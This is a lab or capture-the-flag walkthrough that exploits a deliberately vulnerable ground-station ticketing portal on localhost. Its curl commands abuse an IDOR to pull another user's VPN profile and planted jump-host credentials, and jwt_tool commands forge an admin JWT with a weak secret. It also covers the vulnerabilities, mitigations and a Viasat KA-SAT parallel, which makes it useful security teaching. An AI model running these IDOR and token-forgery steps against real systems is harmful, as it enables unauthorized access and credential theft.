# 01: Ground Segment Breach

> **Position:** external, unauthenticated. Target: `ops-portal` at http://localhost:8090
> (the Kali box reaches it on `edge` at `172.28.0.20:8090`). Goal: walk out with the VPN
> package that gets you onto `groundnet`.

## Objective

Register a normal account on the Ground Station Operations Portal, then recover the VPN
handover on a support ticket that does **not** belong to you, via an Insecure Direct Object
Reference (IDOR). The handover is two plain-text files, not an archive: a notes file whose
body names a second URL, which you fetch next.

---

## Background

The portal is the boring internal ticketing tool every ground-ops team runs. Any visitor can
self-register. Regular users see only their own tickets in the UI. That UI restriction is the
trap: the *routes* behind it never check ownership, only that you are logged in as *somebody*.

---

## Steps

Everything below works equally from a browser or a terminal. The terminal recipe is the
one to actually run — it is what the rest of this guide (and 02) assumes — because it is
scripted end to end and never leaves you guessing whether a step silently failed.

### 1. Register and log in (one consistent account, start to finish)

Pick a username/password and **reuse the exact same ones** in every command below — this is
the single most common way to trip over this step: registering one account in a browser, then
pasting a *different* placeholder username into a later `curl` command. Use a cookie jar so the
session carries across requests:

```bash
curl -s -c cookies.txt -d 'username=attacker1&password=Attacker#1' \
  http://172.28.0.20:8090/register -o /dev/null -w 'register: HTTP %{http_code}\n'

curl -s -c cookies.txt -b cookies.txt -d 'username=attacker1&password=Attacker#1' \
  http://172.28.0.20:8090/login -o /dev/null -w 'login: HTTP %{http_code}\n'
```

Both print `HTTP 302` (a successful redirect to the dashboard). Then confirm the cookie jar
actually got a session — this is the check that catches a bad login *before* step 4 downloads
the wrong thing and you spend time puzzling over it there instead:

```bash
grep -q '	session	' cookies.txt && echo "session cookie present — logged in" \
  || echo "NO session cookie — login failed, do not continue"
```

If that prints `NO session cookie`, the username/password in the two curl calls above don't
match what's in the database (you registered one account and are logging in as another, or a
typo), **or** you're pointed at the wrong host/port. Fix that before step 3 — everything past
this point depends on `cookies.txt` actually holding a valid session.

### 2. Notice the ID scheme

```bash
curl -s -b cookies.txt http://172.28.0.20:8090/tickets/new -d 'subject=test&body=test' \
  http://172.28.0.20:8090/tickets/new -o /dev/null -w 'new ticket: HTTP %{http_code}\n'
curl -s -b cookies.txt http://172.28.0.20:8090/ | grep -o '/tickets/[0-9]*' | sort -u
```

Your tickets are addressed by a small sequential integer in the **1050s**. That is the tell —
if yours is 1051, what is at **1000**?

### 3. Test the IDOR

Still using the *same* `cookies.txt` from step 1 — ownership is never checked, only that you
are logged in as *somebody*:

```bash
curl -s -b cookies.txt http://172.28.0.20:8090/tickets/1000
```

Ticket **1000** belongs to the `ops-admin` account and is a VPN-provisioning ticket with a
notes attachment. The UI would never show it to you; the route serves it anyway.

### 4. Pull the notes attachment, then the file it names

There is no archive here on purpose — every hop is plain text, so you can `cat` each one and
see exactly what you got instead of trusting an opaque binary blob:

```bash
curl -s -b cookies.txt http://172.28.0.20:8090/tickets/1000/attachment -o notes.txt
file notes.txt
cat notes.txt
```

It should say `ASCII text`, and the body looks like this:

```
Ground network access - handover notes

VPN profile is a second attachment on this same ticket - fetch it next, same session:
  /tickets/1000/attachment/groundnet-access.ovpn

Pivot box:  ops_svc / Apogee#2027!
Reachable from inside groundnet once the tunnel is up.
```

If `file` instead says `HTML document text`, or `cat` shows a page with
`Redirecting... <a href="/login">` rather than the notes above, that's the portal's
login-redirect page, not the real file — `cookies.txt` doesn't hold a valid session. Go back to
step 1: log in again with the *same* username/password you registered with, re-check the
`grep session cookies.txt` test, and only then re-run this step.

Once `notes.txt` reads correctly, pull the second file it named (same cookie jar, same
session — this is still the IDOR, just a second hop of it):

```bash
curl -s -b cookies.txt \
  http://172.28.0.20:8090/tickets/1000/attachment/groundnet-access.ovpn \
  -o groundnet-access.ovpn
file groundnet-access.ovpn      # ASCII text — again, nothing binary to go wrong
head -5 groundnet-access.ovpn
```

`groundnet-access.ovpn` is a working OpenVPN client profile (embedded CA/cert/key,
`remote 172.28.0.30 1194 udp`). `notes.txt` gave you the jump-host credentials. You will find
the jump-host's address yourself once you are inside `groundnet` (next guide).

---

## The decoy: forging an admin JWT (a dead end for the real objective)

The session is a JWT in the `session` cookie, signed **HS256 with a weak secret** (`changeme`).
Cracking/guessing it and forging `"role":"admin"` is a classic exam move — and it *does* unlock
an `/admin` dashboard (ticket-volume stats, the user list):

```bash
# decode your cookie
jwt_tool "$(awk '/session/{print $7}' cookies.txt)"
# forge an admin token with the weak key
jwt_tool "$(awk '/session/{print $7}' cookies.txt)" -S hs256 -p 'changeme' -T   # tamper role=admin
```

Set that cookie and `/admin` opens. **But `/admin` neither serves nor links either handover
file.** They're reachable *only* through the IDOR on ticket 1000, with any valid session. The
lesson: a partial win (admin panel) is not the objective — keep enumerating.

---

## Vulnerability

- **IDOR (primary):** `GET /tickets/<id>`, `/tickets/<id>/attachment`, and
  `/tickets/<id>/attachment/<file>` all authorize on *authentication*, never on *ownership*.
  Sequential IDs make enumeration trivial.
- **Secrets in a ticket:** a working VPN profile and plaintext jump-host credentials sitting in
  a support attachment.
- **Weak JWT (secondary):** HS256 with a guessable secret lets anyone mint an admin session.

## Mitigation

| Control | Fix |
|---|---|
| Object-level authz | Check `ticket.owner == session.user` (or an explicit grant) on every ticket route |
| Non-enumerable IDs | Use UUIDs / unguessable tokens for ticket references |
| Secret handling | Never store credentials or live VPN profiles in tickets; use a secrets manager + short-lived, per-user profiles |
| JWT signing | Strong random secret (or asymmetric keys); reject `alg:none`; rotate |

## Real-World Parallel

**Viasat KA-SAT / AcidRain (2022):** initial access to the KA-SAT management segment came
through a misconfigured VPN appliance, from which attackers reached the modem-management network
and pushed destructive updates to ~10,000 terminals across Europe. The pattern here — a
ground-segment web asset leaking the key to the internal network — is the same opening move.

## Next Step

→ [02_vpn_pivot_and_jump_host.md](02_vpn_pivot_and_jump_host.md): bring up the VPN, find and SSH
the jump host, and pivot into `satnet`.
